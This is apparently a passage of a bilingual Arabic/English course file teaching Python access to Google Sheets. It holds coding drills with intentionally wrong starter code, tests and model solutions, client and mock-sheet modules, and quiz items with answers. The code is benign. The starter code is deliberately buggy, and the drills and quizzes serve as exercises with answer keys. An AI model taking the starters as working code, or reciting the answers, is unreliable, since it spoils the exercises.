    D(B('اكتب `plan(rows, prices, column)`: تجهّز طلباً مجمّعاً واحداً. `rows` كما في التدريب الثاني، و`prices` قاموس من الرمز إلى السعر الجديد، و`column` حرف عمود السعر. أعد زوجاً: قائمة `{"range": "Products!C3", "values": [[239]]}` لما **تغيّر** سعره فقط بترتيب `rows`، ثم قائمة جمل لإنسان: رمز ليس في الجدول `"P-9: not in the sheet"`، ورمز في أكثر من صف `"P-1: in rows 2, 5"`، بترتيب `prices`. والرمز المكرر لا يُكتب.', 'Write `plan(rows, prices, column)`: it prepares one batch. The `rows` are those of the second drill, `prices` is a dictionary from the sku to the new price, and `column` is the letter of the price column. Return a pair: a list of `{"range": "Products!C3", "values": [[239]]}` only for the prices that **changed**, in the order of `rows`; and a list of sentences for a person: a sku that is not in the sheet `"P-9: not in the sheet"`, and one that is in several rows `"P-1: in rows 2, 5"`, in the order of `prices`. A sku that is there twice is not written.'),
      `def plan(rows, prices, column):
    data = []
    for row in rows:
        data.append({"range": f"Products!{column}{row['row']}", "values": [[prices[row["sku"]]]]})
    return data, []`,
      { test: `sheet = [{"row": 2, "sku": "P-1", "price": 250}, {"row": 3, "sku": "P-2", "price": 900}, {"row": 5, "sku": "P-3", "price": "12,50"}, {"row": 7, "sku": "P-4", "price": 10}]
data, notes = plan(sheet, {"P-3": 12.5, "P-9": 1, "P-1": 239, "P-4": 10}, "C")
assert data == [{"range": "Products!C2", "values": [[239]]}, {"range": "Products!C5", "values": [[12.5]]}], data
assert notes == ["P-9: not in the sheet"], notes
twice = sheet + [{"row": 9, "sku": "P-1", "price": 260}]
data, notes = plan(twice, {"P-1": 239, "P-2": 870}, "F")
assert data == [{"range": "Products!F3", "values": [[870]]}] and notes == ["P-1: in rows 2, 9"], (data, notes)
assert plan(sheet, {}, "C") == ([], []) and plan([], {"P-1": 5}, "C") == ([], ["P-1: not in the sheet"])` },
      [B('اصنع أولاً قاموساً من الرمز إلى قائمة صفوفه.', 'First make a dictionary from each sku to the list of its rows.'), B('اكتب الصف إن كان رمزه في `prices`، وله صف واحد، و`row["price"] != prices[sku]`.', 'Write a row if its sku is in `prices`, it has one row only, and `row["price"] != prices[sku]`.')],
      `def plan(rows, prices, column):
    where = {}
    for row in rows:
        where.setdefault(row["sku"], []).append(row["row"])
    data = [{"range": f"Products!{column}{row['row']}", "values": [[prices[row["sku"]]]]}
            for row in rows if row["sku"] in prices and len(where[row["sku"]]) == 1 and row["price"] != prices[row["sku"]]]
    notes = []
    for sku in prices:
        if sku not in where:
            notes.append(f"{sku}: not in the sheet")
        elif len(where[sku]) > 1:
            notes.append(f"{sku}: in rows {', '.join(map(str, where[sku]))}")
    return data, notes`),
    D(B('برامجك كلها تدخل بالحساب نفسه. اكتب `too_many(programs, limit=60)`: ‏`programs` قاموس من اسم البرنامج إلى قائمة ثوانٍ، وكل ثانية طلب واحد. أعد قاموساً من رقم الدقيقة إلى أسماء البرامج التي طلبت فيها، مرتبة أبجدياً، للدقائق التي **تجاوز** فيها المجموع الحد. والدقيقة 0 هي الثواني من 0 حتى ما قبل 60.', 'All of your programs sign in with the same account. Write `too_many(programs, limit=60)`: `programs` is a dictionary from the name of a program to a list of seconds, and each second is one request. Return a dictionary from the number of the minute to the names of the programs that asked in it, in alphabetical order, for the minutes in which the sum is **over** the limit. Minute 0 is the seconds from 0 to just before 60.'),
      `def too_many(programs, limit=60):
    return {name: len(seconds) for name, seconds in programs.items() if len(seconds) > limit}`,
      { test: `night = {"prices": [0.5] * 40 + [70] * 5, "bank report": [59.9] * 30 + [60] * 10, "mail": [200]}
assert too_many(night) == {0: ["bank report", "prices"]}, too_many(night)
assert too_many({"a": list(range(60))}) == {}, "60 are allowed"
assert too_many({"a": [1] * 61, "b": [130]}) == {0: ["a"]}
assert too_many({"z": [125, 126], "a": [179], "m": [60]}, limit=2) == {2: ["a", "z"]}
assert too_many({}) == {}` },
      [B('رقم الدقيقة `int(second // 60)`.', 'The number of the minute is `int(second // 60)`.'), B('اجمع في قاموس واحد: الدقيقة ⇐ قائمة أسماء، اسم لكل طلب. ثم طولها هو المجموع، و`sorted(set(…))` هو الجواب.', 'Collect in one dictionary: the minute, and a list with a name for each request. Its length is the sum, and `sorted(set(…))` is the answer.')],
      `def too_many(programs, limit=60):
    asked = {}
    for name, seconds in programs.items():
        for second in seconds:
            asked.setdefault(int(second // 60), []).append(name)
    return {minute: sorted(set(names)) for minute, names in sorted(asked.items()) if len(names) > limit}`)
  ],
  code: [
    C(B('`outside.py`: ثلاثة معانٍ لكل خدمة في الخارج', '`outside.py`: three meanings for each service outside'), `"""outside.py: a service that is not ours. Each of them says “no” in its own way, and here are the three that matter to us."""
import httpx


class Outside(Exception):
    """Something went wrong at a service of somebody else."""


class Later(Outside):
    """Nothing was done, or twice does no harm. Ask again, after so many seconds."""

    def __init__(self, text: str, seconds: float) -> None:
        super().__init__(text)
        self.seconds = seconds


class Refused(Outside):
    """Nothing was done, and it will be the same each time, until a person changes something."""


class Unknown(Outside):
    """We sent it, and do not know what became of it. Perhaps it was done, and perhaps not."""


def perhaps(text: str, harmless: bool) -> Outside:
    """Was it done? We cannot tell. If twice does no harm (\`harmless\`), then we simply ask again."""
    return Later(text, 10) if harmless else Unknown(text)


def ask(line: httpx.Client, method: str, url: str, harmless: bool = True, **more) -> httpx.Response:
    """One request. What goes wrong on the way becomes one of the three words. What the service itself says stands in the answer."""
    name = line.base_url.host
    try:
        answer = line.request(method, url, **more)
    except (httpx.ConnectError, httpx.ConnectTimeout):
        raise Later(f"{name} cannot be reached", 10) from None                  # nothing has left us
    except httpx.TransportError as error:
        raise perhaps(f"{name} did not answer ({type(error).__name__})", harmless) from None
    if answer.status_code >= 500:
        raise perhaps(f"{name} is ill ({answer.status_code})", harmless)
    return answer


def told(answer: httpx.Response) -> dict:
    """What it says. An empty dictionary, if that is a page for people."""
    try:
        found = answer.json()
    except ValueError:
        return {}
    return found if isinstance(found, dict) else {}`, { show: 1 }),
    C(B('`sheets.py`: ما نحتاج إليه من Google Sheets', '`sheets.py`: what we need from Google Sheets'), `"""sheets.py: what we need from Google Sheets, and no more. \`line\` goes to Google, or to play_google.py."""
import httpx

from outside import Later, Refused, ask, told

HOME = "https://sheets.googleapis.com"


def google(key_file: str) -> httpx.Client:
    """The line to the real one: uv add google-auth requests"""
    from google.auth.exceptions import GoogleAuthError, RefreshError
    from google.auth.transport.requests import Request
    from google.oauth2.service_account import Credentials
    robot = Credentials.from_service_account_file(key_file, scopes=["https://www.googleapis.com/auth/spreadsheets"])

    def sign(request: httpx.Request) -> httpx.Request:
        if not robot.valid:                                         # a pass of Google lives for an hour
            try:
                robot.refresh(Request())
            except GoogleAuthError as error:
                if isinstance(error, RefreshError) and not error.retryable:       # the key was switched off, or the clock of our computer is wrong
                    raise Refused(f"Google gives us no pass: {error.args[0]}") from None
                raise Later("Google gives us no pass at the moment", 30) from None
        request.headers["Authorization"] = f"Bearer {robot.token}"
        return request
    return httpx.Client(base_url=HOME, auth=sign, timeout=30)


def letters(column: int) -> str:
    """1 → A, 26 → Z, 27 → AA"""
    text = ""
    while column:
        column, rest = divmod(column - 1, 26)
        text = chr(65 + rest) + text
    return text


class Sheets:
    def __init__(self, line: httpx.Client, number: str) -> None:
        self.line, self.values = line, f"/v4/spreadsheets/{number}/values"

    def _ask(self, method: str, what: str, harmless: bool = True, **more) -> dict:
        answer = ask(self.line, method, self.values + what, harmless, **more)
        if answer.status_code == 200:
            return told(answer)
        text = told(answer).get("error", {}).get("message", answer.text[:200])
        if answer.status_code == 429:
            raise Later(text, 60)                                   # the count begins again each minute
        raise Refused(f"{answer.status_code}: {text}")

    def _read(self, tab: str) -> list[list]:
        return self._ask("GET", f"/'{tab}'", params={"valueRenderOption": "UNFORMATTED_VALUE"}).get("values", [])

    def _write(self, data: list[dict]) -> None:
        """Any number of cells in one request, and all of them or none. RAW: a text stays the text that it is."""
        self._ask("POST", ":batchUpdate", json={"valueInputOption": "RAW", "data": data})

    def rows(self, tab: str) -> list[dict]:
        """One dictionary for each row, by the names in the first row. \`row\` is its number in the sheet, and only good for now."""
        names, *lines = self._read(tab) or [[]]
        names = [str(name).strip().lower() for name in names]
        if twice := {name for name in names if name and names.count(name) > 1}:
            raise Refused(f"the tab {tab} has more than one column with the name {', '.join(sorted(twice))}")
        return [{"row": number} | dict(zip(names, line + [""] * len(names))) for number, line in enumerate(lines, 2) if any(value != "" for value in line)]

    def find(self, tab: str, key: str, value: str, name: str) -> tuple[tuple[int, int], object]:
        """Where is it at this moment? In the row whose \`key\` is \`value\`, in the column \`name\`. Returns the place for \`write\`, and what stands there now."""
        names, *lines = self._read(tab) or [[]]
        names = [str(one).strip().lower() for one in names]
        for needed in (key, name):
            if names.count(needed) != 1:
                raise Refused(f"the tab {tab} has {names.count(needed)} columns with the name {needed}")
        lines = [line + [""] * len(names) for line in lines]
        found = [number for number, line in enumerate(lines, 2) if str(line[names.index(key)]).strip() == value]
        if len(found) != 1:
            raise Refused(f"{value} is in {len(found)} rows of the tab {tab}")
        return (found[0], names.index(name) + 1), lines[found[0] - 2][names.index(name)]

    def write(self, tab: str, cells: dict[tuple[int, int], object]) -> None:
        """{(row, column): value}. Ask \`find\` for the place, just before."""
        if cells:
            self._write([{"range": f"'{tab}'!{letters(column)}{row}", "values": [[value]]} for (row, column), value in cells.items()])

    def replace(self, tab: str, lines: list[list]) -> None:
        """The whole tab, for a tab that only we write. If it was longer before, the rest is emptied: "" empties a cell."""
        before = self._read(tab)
        wide = max(map(len, lines + before), default=0)
        full = [line + [""] * (wide - len(line)) for line in lines + [[]] * (len(before) - len(lines))]
        if full:
            self._write([{"range": f"'{tab}'!A1", "values": full}])

    def add(self, tab: str, lines: list[list]) -> None:
        """New rows at the end. Twice would be two rows, so here a broken line is not harmless."""
        if lines:
            self._ask("POST", f"/'{tab}'!A1:append", harmless=False, params={"valueInputOption": "RAW", "insertDataOption": "INSERT_ROWS"}, json={"values": lines})`, { show: 1 }),
    C(B('`play_google.py`: جدول للتدريب، بلا حساب', '`play_google.py`: a practice sheet, with no account'), `"""play_google.py: a Google Sheet on your own computer. It answers in the form of the real one, and has its habits. No account, and no internet."""
import json
import re
import time
from collections.abc import Callable

import httpx


def typed(value: object) -> object:
    """What Google does with a text that somebody types into a cell. USER_ENTERED does the same."""
    if isinstance(value, str) and value.startswith("="):
        return f"(Google runs {value})"
    if isinstance(value, str) and re.fullmatch(r"\\+?\\d+(\\.\\d+)?", value):
        return float(value) if "." in value else int(float(value))                # a number has no zero in front, and about 15 good digits
    return value


class PlayGoogle:
    def __init__(self, tabs: dict[str, list[list]], a_minute: int = 60, clock: Callable[[], float] = time.time) -> None:
        self.tabs, self.a_minute, self.clock = tabs, a_minute, clock
        self.shared = True
        self.asked: list[tuple[int, str]] = []                                    # the minute, and “Read” or “Write”

    def __call__(self, request: httpx.Request) -> httpx.Response:
        now = (int(self.clock() // 60), "Read" if request.method == "GET" else "Write")
        if self.asked.count(now) >= self.a_minute:
            return self.no(429, "RESOURCE_EXHAUSTED", f"Quota exceeded for quota metric '{now[1]} requests' and limit '{now[1]} requests per minute per user'")
        self.asked.append(now)
        if not self.shared:
            return self.no(403, "PERMISSION_DENIED", "The caller does not have permission")
        what, body = request.url.path.split("/values", 1)[1], json.loads(request.content or b"{}")
        try:
            if what == ":batchUpdate":
                for part in body["data"]:
                    self.put(part["range"], part["values"], body["valueInputOption"])
                return httpx.Response(200, json={"totalUpdatedCells": sum(len(row) for part in body["data"] for row in part["values"])})
            if what.endswith(":append"):
                tab = self.tabs[self.place(what[1:-7])[0]]
                self.put(f"{self.place(what[1:-7])[0]}!A{len(tab) + 1}", body["values"], request.url.params["valueInputOption"])
                return httpx.Response(200, json={"updates": {"updatedRows": len(body["values"])}})
            return httpx.Response(200, json={"range": what[1:], "majorDimension": "ROWS"} | self.get(what[1:], request.url.params.get("valueRenderOption", "FORMATTED_VALUE")))
        except KeyError:
            return self.no(400, "INVALID_ARGUMENT", f"Unable to parse range: {what[1:]}")

    def place(self, a1: str) -> tuple[str, int, int]:
        """“Products!C7” → (“Products”, 7, 3)"""
        tab, _, cell = a1.rpartition("!") if "!" in a1 else (a1, "", "")
        tab = tab.strip("'")
        if tab not in self.tabs:
            raise KeyError(tab)
        letters, row = re.match(r"([A-Z]*)(\\d*)", cell).groups()
        column = 0
        for letter in letters:
            column = column * 26 + ord(letter) - 64
        return tab, int(row or 1), column or 1

    def put(self, a1: str, values: list[list], how: str) -> None:
        tab, row, column = self.place(a1)
        for down, line in enumerate(values, row - 1):
            while len(self.tabs[tab]) <= down:
                self.tabs[tab].append([])
            old = self.tabs[tab][down]
            old.extend([""] * (column - 1 + len(line) - len(old)))
            old[column - 1:column - 1 + len(line)] = [typed(value) if how == "USER_ENTERED" else value for value in line]

    def get(self, a1: str, how: str) -> dict:
        """What is empty at the end of a row, or of the tab, does not come. And without UNFORMATTED_VALUE each number comes as a text, the way people see it."""
        rows = []
        for row in self.tabs[self.place(a1)[0]]:
            row = [str(value) if how == "FORMATTED_VALUE" else value for value in row]
            while row and row[-1] == "":
                row.pop()
            rows.append(row)
        while rows and not rows[-1]:
            rows.pop()
        return {"values": rows} if rows else {}

    def no(self, code: int, status: str, message: str) -> httpx.Response:
        return httpx.Response(code, json={"error": {"code": code, "message": message, "status": status}})`, { show: 1 }),
    C(B('`try_sheets.py`: جرّبه على جدول التدريب، ثم على جدولك', '`try_sheets.py`: try it with the practice sheet, and then with yours'), `"""try_sheets.py: a practice sheet, with no account:   python try_sheets.py
Your own:   uv add google-auth requests   and then   python try_sheets.py key.json <the long id in the address of the sheet>
It needs a tab Products with the columns sku and price, and an empty tab Robot. Share it with the address that is printed."""
import json
import sys

import httpx

from outside import Outside
from play_google import PlayGoogle
from sheets import HOME, Sheets, google

if sys.argv[1:]:
    with open(sys.argv[1], encoding="utf-8") as file:
        print("share the sheet with:", json.load(file)["client_email"])
    sheets = Sheets(google(sys.argv[1]), sys.argv[2])
else:
    play = PlayGoogle({"Products": [["sku", " Price "], ["00123", 1250], ["P-101", 99.5], ["P-102", "12,50"]], "Robot": []})
    sheets = Sheets(httpx.Client(base_url=HOME, transport=httpx.MockTransport(play)), "practice")

try:
    lines = [["sku", "with VAT"]]
    for row in sheets.rows("Products"):
        if isinstance(row.get("price"), (int, float)):
            lines.append([str(row["sku"]), (round(row["price"] * 100) * 115 + 50) // 100 / 100])      # in halalas, and then back
        else:
            print(f"row {row['row']}: the price {row.get('price')!r} is not a number, so I leave it alone")
    sheets.replace("Robot", lines)
    print("the tab Robot:", *sheets.rows("Robot"), sep="\\n  ")
    for sku, _ in lines[1:2]:
        (row, column), price = sheets.find("Products", "sku", sku, "price")                            # where is it at this moment, and what stands there?
        print(f"{sku}: row {row}, column {column}, and it costs {price}")
except Outside as error:
    print(f"{type(error).__name__}: {error}")`, { show: 1 })
  ],
  words: [
    W('service account', 'حساب للبرنامج نفسه، لا لإنسان', 'an account for the program itself, and not for a person', 'Share the sheet with the address of the service account.'),
    W('OAuth scope', 'نوع ما يُسمح للبرنامج أن يفتحه', 'the kind of thing that a program is allowed to open', 'The OAuth scope covers sheets, and not the whole Drive.'),
    W('consent screen', 'شاشة يوافق فيها الإنسان على ما سيفتحه البرنامج', 'the screen on which a person agrees to what the program will open', 'The consent screen says that the app can see your files.'),
    W('A1 notation', 'كتابة مكان الخلايا مثل `Products!C2:C9`', 'the way to write where cells are, such as `Products!C2:C9`', 'In A1 notation the tab stands before the exclamation mark.'),
    W('quota', 'كم طلباً تسمح لك الخدمة به في مدة', 'how many requests a service lets you send within a time', 'Two programs share one quota when they share an account.'),
    W('batch update', 'تغييرات كثيرة في طلب واحد: كلها أو لا شيء', 'many changes in one request: all of them, or none', 'One batch update writes 250 prices.')
  ],
  read: [
    R('Google Sheets API: Usage limits', 'https://developers.google.com/workspace/sheets/api/limits', 'اقرأ الجدول، ثم الفقرة «Behavior and limitations».', 'Read the table, and then the part “Behavior and limitations”.'),
    R('gspread: Authentication', 'https://docs.gspread.org/en/latest/oauth2.html', 'اقرأ الجزء عن حساب الخدمة خطوة خطوة، قبل أن تجرّب جدولك.', 'Read the part on the service account step by step, before you try a sheet of your own.')
  ],
  challenge: B('ورقة `Products` يكتب فيها الناس، وورقة `Robot` لبرنامجك وحده. اقرأ الأولى، واترك الأسعار التي لا تفهمها مع سطر لكل واحد منها، واكتب في الثانية لكل رمز: السعر مع الضريبة، ووقت الكتابة. ثم كن أنت الإنسان: رتّب الورقة، وأضف عموداً في وسطها، وانسخ صفاً، واكتب `12,50`، وامسح `Robot` كلها. بعد كل واحدة شغّل برنامجك مرة أخرى. كل شيء يجب أن يعود صحيحاً، أو أن يقول لك جملة واضحة.',
    'People write into the tab `Products`, and the tab `Robot` is for your program only. Read the first one, leave out the prices that you do not understand with a line for each of them, and write into the second one for each sku: the price with VAT, and the time of writing. Then be the people yourself: sort the tab, add a column in the middle, copy a row, type `12,50`, and empty the whole of `Robot`. Run your program again after each of these. Everything has to be right again, or you get a clear sentence.'),
  quiz: [
    Q(B('برنامجك الجديد يسمع `403: The caller does not have permission`، وملف المفتاح سليم. ما أول ما تفحصه؟', 'Your new program hears `403: The caller does not have permission`, and its key file is fine. What do you check first?'),
      [B('هل شوركت الورقة مع عنوانه؟', 'Was the sheet shared with its address?'), B('هل تجاوز عدد الطلبات في الدقيقة؟', 'Did it send too many requests in a minute?'), B('هل اسم العمود مكتوب صحيحاً؟', 'Is the name of the column spelled right?'), B('هل انتهت مدة التصريح بعد ساعة؟', 'Did its pass run out after an hour?')],
      B('حساب الخدمة زميل جديد: لا يرى شيئاً حتى يشاركه أحد. والعدد الزائد جوابه `429`، والعمود لا تعرفه Google أصلاً.', 'A service account is a new colleague: it sees nothing until somebody shares it. Too many requests are a `429`, and Google knows nothing of your columns.')),
    Q(B('رقم الطلب عندك 17 خانة. وفي الجدول أول 15 خانة منه صحيحة، وآخره مختلف. ماذا حدث؟', 'On your side the number of an order has 17 digits. In the sheet its first 15 digits are right, and its end is different. What happened?'),
      [B('كُتب رقماً، لا نصاً', 'It was written as a number, not as a text'), B('قسمه أحدهم على 100', 'Somebody divided it by 100'), B('غيّره ترتيب الجدول', 'Sorting the table changed it'), B('قُطع لأنه أطول من الخلية', 'It was cut, as it is longer than the cell')],
      B('في الرقم نحو 15 خانة صحيحة، وما بعدها يُقرَّب بلا خطأ يظهر. المعرّف نص دائماً، مع `RAW`.', 'A number has about 15 good digits, and what comes after them is rounded without an error. An id is always a text, with `RAW`.')),
    Q(B('أي هذه يخرج إلى الجدول رقماً؟', 'Which of these goes out to the sheet as a number?'),
      [B('سعر المنتج بالريال', 'The price of the product in riyals'), B('هاتف الزبون', 'The phone of the customer'), B('الباركود على العلبة', 'The barcode on the box'), B('رقم الطلب في المتجر', 'The number of the order in the shop')],
      B('السعر وحده سيجمعه الناس. والباقي أسماء مكتوبة بأرقام، وأول صفر فيها جزء منها.', 'Only the price will be added up by people. The others are names made of digits, and a zero at their front is a part of them.')),
    Q(B('تقريران بحساب خدمة واحد. كل منهما وحده يعمل، ومعاً يسمعان `429`. لماذا؟', 'Two reports use one service account. Each of them works alone, and together they hear a `429`. Why?'),
      [B('الحصة للحساب، فهما يتقاسمانها', 'The quota belongs to the account, so they share it'), B('الورقة لا تُفتح من برنامجين معاً', 'A sheet cannot be opened by two programs at once'), B('للبرنامج الثاني صلاحيات أقل', 'The second program has fewer rights'), B('كل تقرير يقفل الجدول حتى ينتهي', 'Each report locks the table until it is done')],
      B('حساب الخدمة مستخدم واحد، مهما كثر من يدخل به. اجمع الطلبات، أو أعط الجار الثقيل حساباً خاصاً.', 'A service account is one user, however many sign in with it. Put the requests together, or give the heavy neighbour an account of its own.')),
    Q(B('سعرك في ورقة `Robot`، ومعادلة `XLOOKUP` في ورقة الناس. رتّب أحدهم ورقته. ماذا يرى؟', 'Your price is in the tab `Robot`, and a formula with `XLOOKUP` is in the tab of the people. Somebody sorts their tab. What do they see?'),
      [B('كل سعر بجانب منتجه', 'Each price next to its product'), B('الأسعار في ترتيبها القديم', 'The prices in their old order'), B('خلايا فارغة حتى الليلة التالية', 'Empty cells until the next night'), B('خطأ، لأن الصفوف تحركت', 'An error, as the rows have moved')],
      B('المعادلة تبحث بالرمز لا بالمكان، وهي تتحرك مع صفها. ولا يكتب أحدكما في ورقة الآخر.', 'The formula searches by the sku and not by the place, and it moves with its row. And neither of you writes into the tab of the other.')),
    Q(B('برنامج يعمل بـ OAuth، نجح أسبوعاً، ثم صار يسمع `invalid_grant` كل ليلة. ما السبب المرجّح؟', 'A program works with OAuth. It was fine for a week, and since then it hears `invalid_grant` each night. What is the likely reason?'),
      [B('شاشة الموافقة ما زالت على Testing', 'The consent screen is still in “Testing”'), B('الجدول صار أكبر من المسموح', 'The sheet has grown too large'), B('الحصة اليومية انتهت', 'The quota of the day is used up'), B('أحدهم غيّر اسم الورقة', 'Somebody has renamed the tab')],
      B('في هذه الحالة يعيش تصريح التجديد 7 أيام. انشر التطبيق، أو استعمل حساب خدمة لبرنامج يعمل وحده. ولا توجد حصة يومية.', 'In that state a refresh token lives for 7 days. Publish the app, or use a service account for a program that works alone. And there is no quota for the day.')),
    T(B('وصل هذا من الجدول. ما نوع الخطأ الذي يرفعه آخر سطر؟\n\n```python\nvalues = [["sku", "price", "note"], ["P-1"], ["P-2", 50]]\nfor row in values[1:]:\n    print(row[1])\n```', 'This came from the sheet. What kind of error does the last line raise?\n\n```python\nvalues = [["sku", "price", "note"], ["P-1"], ["P-2", 50]]\nfor row in values[1:]:\n    print(row[1])\n```'),
      ['IndexError', 'IndexError: list index out of range'],
      B('الفارغ في آخر الصف لا يأتي، فأول صف فيه عنصر واحد. أكمل الناقص بـ `""`، واقرأ بالاسم.', 'What is empty at the end of a row does not come, so the first row has one element. Fill up what is missing with `""`, and read by the name.'), null,
      'values = [["sku", "price", "note"], ["P-1"], ["P-2", 50]]\ntry:\n    for row in values[1:]:\n        row[1]\nexcept Exception as e:\n    print(type(e).__name__)'),
    T(B('في طلب مجمّع واحد 300 خلية. كم تأخذ من حصة الدقيقة؟', 'One batch has 300 cells in it. How much of the quota of the minute does it take?'),
      ['1', 'one', '1 request'],
      B('الطلب يُعد، لا ما فيه. وهو كله أو لا شيء: نطاق خاطئ واحد يوقف الـ 300.', 'What counts is the request, and not what is in it. And it is all or nothing: a single wrong range stops all 300.')),
    O(B('رتّب ليلة برنامج الأسعار.', 'Put the night of the price program in order.'),
      [B('يقرأ ورقة الناس بأسماء الأعمدة', 'It reads the tab of the people, by the names of the columns'), B('يسأل المتاجر عن الأسعار', 'It asks the shops for their prices'), B('يحفظ الأسعار في قاعدته', 'It keeps the prices in its own database'), B('يكتب ورقته `Robot` في طلب واحد', 'It writes its own tab `Robot`, in one request'), B('يرسل لإنسان الصفوف التي لم يفهمها', 'It sends a person the rows that it did not understand')],
      B('القاعدة قبل الورقة: لو سمع `429` أو مُسحت الورقة، كتبها من جديد بلا أن يزور المتاجر مرة ثانية.', 'The database comes before the sheet: if it hears a `429`, or somebody empties the tab, it writes the tab again without visiting the shops a second time.'))
  ]
};
